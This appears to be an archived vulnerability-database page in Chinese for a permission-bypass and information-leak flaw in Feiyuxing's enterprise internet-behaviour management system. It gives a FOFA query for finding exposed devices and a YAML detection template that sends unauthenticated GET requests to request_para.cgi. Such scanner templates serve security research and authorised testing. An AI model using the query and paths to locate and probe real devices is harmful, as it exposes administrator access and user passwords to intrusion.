---
title: 'feiyuxing-info-leak: 飞鱼星 企业级智能上网行为管理系统 权限绕过信息泄露漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 飞鱼星
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/feiyuxing-info-leak.yaml
biupoc_url: https://poc.biu.life/ti/51wh40fPmYUP3RkTffEznB5syf_jPs1F2l9MeOQowxAQfdzlYD-AlUGDVnVWbOrq9zQoG6VUmVqtuzn3pVyH1fnsN1FmbIG4GCJYiSGfrGT4UZHbWrktSDZTCeSuU29NXzIl5Wpj5stBLoLqyI4b9wJRTy-Zf_K7UxnElJ0tVyQ
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E9%A3%9E%E9%B1%BC%E6%98%9F-%E4%BC%81%E4%B8%9A%E7%BA%A7%E6%99%BA%E8%83%BD%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/343032.html
- https://www.saury.net/1697.html
- https://cloud.tencent.com/developer/article/2070006
- https://www.cnblogs.com/kn1fe/p/14679323.html
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/_book/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E9%A3%9E%E9%B1%BC%E6%98%9F/%E9%A3%9E%E9%B1%BC%E6%98%9F%20%E4%BC%81%E4%B8%9A%E7%BA%A7%E6%99%BA%E8%83%BD%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-32082
- https://peiqi.wgpsec.org/wiki/iot/%E9%A3%9E%E9%B1%BC%E6%98%9F/%E9%A3%9E%E9%B1%BC%E6%98%9F%20%E5%AE%B6%E7%94%A8%E6%99%BA%E8%83%BD%E8%B7%AF%E7%94%B1%20cookie.cgi%20%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87.html
- https://blog.csdn.net/qq_39894062/article/details/137018495
- https://stack.chaitin.com/poc/detail/528
---

# feiyuxing-info-leak: 飞鱼星 企业级智能上网行为管理系统 权限绕过信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/51wh40fPmYUP3RkTffEznB5syf_jPs1F2l9MeOQowxAQfdzlYD-AlUGDVnVWbOrq9zQoG6VUmVqtuzn3pVyH1fnsN1FmbIG4GCJYiSGfrGT4UZHbWrktSDZTCeSuU29NXzIl5Wpj5stBLoLqyI4b9wJRTy-Zf_K7UxnElJ0tVyQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：飞鱼星
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

飞鱼星 企业级智能上网行为管理系统 存在权限绕过以及信息泄露漏洞，可以获取管理员权限以及用户密码fofa: title="飞鱼星企业级智能上网行为管理系统"

## PoC

```yaml
id: feiyuxing-info-leak

info:
  name: 飞鱼星 企业级智能上网行为管理系统 权限绕过信息泄露漏洞
  author: zan8in
  severity: high
  description: |
    飞鱼星 企业级智能上网行为管理系统 存在权限绕过以及信息泄露漏洞，可以获取管理员权限以及用户密码
    fofa: title="飞鱼星企业级智能上网行为管理系统"
  reference:
    - http://wiki.peiqi.tech/wiki/iot/%E9%A3%9E%E9%B1%BC%E6%98%9F/%E9%A3%9E%E9%B1%BC%E6%98%9F%20%E4%BC%81%E4%B8%9A%E7%BA%A7%E6%99%BA%E8%83%BD%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: GET
      path: /request_para.cgi?parameter=wifi_get_5g_host
    expression: response.status == 200 && response.body.bcontains(b'"wl_enable_5g":') && response.body.bcontains(b'"wl_hide_5g":')
  r1:
    request:
      method: GET
      path: /request_para.cgi?parameter=wifi_info
    expression: response.status == 200 && response.body.bcontains(b'"wl_enable_2g":') && response.body.bcontains(b'"wl_enable_5g":')
  r2:
    request:
      method: GET
      path: /request_para.cgi?parameter=wifi_info
    expression: response.status == 200 && response.body.bcontains(b'"wl_enable_2g":') && response.body.bcontains(b'"wl_hide_2g":')
expression: r0() || r1() || r2()
```

独立文件：[`pocs/2025/2025_feiyuxing-info-leak-飞鱼星-企业级智能上网行为管理系统-权限绕过信息泄露漏洞.yaml`](../../pocs/2025/2025_feiyuxing-info-leak-飞鱼星-企业级智能上网行为管理系统-权限绕过信息泄露漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/feiyuxing-info-leak.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E9%A3%9E%E9%B1%BC%E6%98%9F-%E4%BC%81%E4%B8%9A%E7%BA%A7%E6%99%BA%E8%83%BD%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/343032.html
- https://www.saury.net/1697.html
- https://cloud.tencent.com/developer/article/2070006
- https://www.cnblogs.com/kn1fe/p/14679323.html
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/_book/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E9%A3%9E%E9%B1%BC%E6%98%9F/%E9%A3%9E%E9%B1%BC%E6%98%9F%20%E4%BC%81%E4%B8%9A%E7%BA%A7%E6%99%BA%E8%83%BD%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-32082
- https://peiqi.wgpsec.org/wiki/iot/%E9%A3%9E%E9%B1%BC%E6%98%9F/%E9%A3%9E%E9%B1%BC%E6%98%9F%20%E5%AE%B6%E7%94%A8%E6%99%BA%E8%83%BD%E8%B7%AF%E7%94%B1%20cookie.cgi%20%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87.html
- https://blog.csdn.net/qq_39894062/article/details/137018495
- https://stack.chaitin.com/poc/detail/528
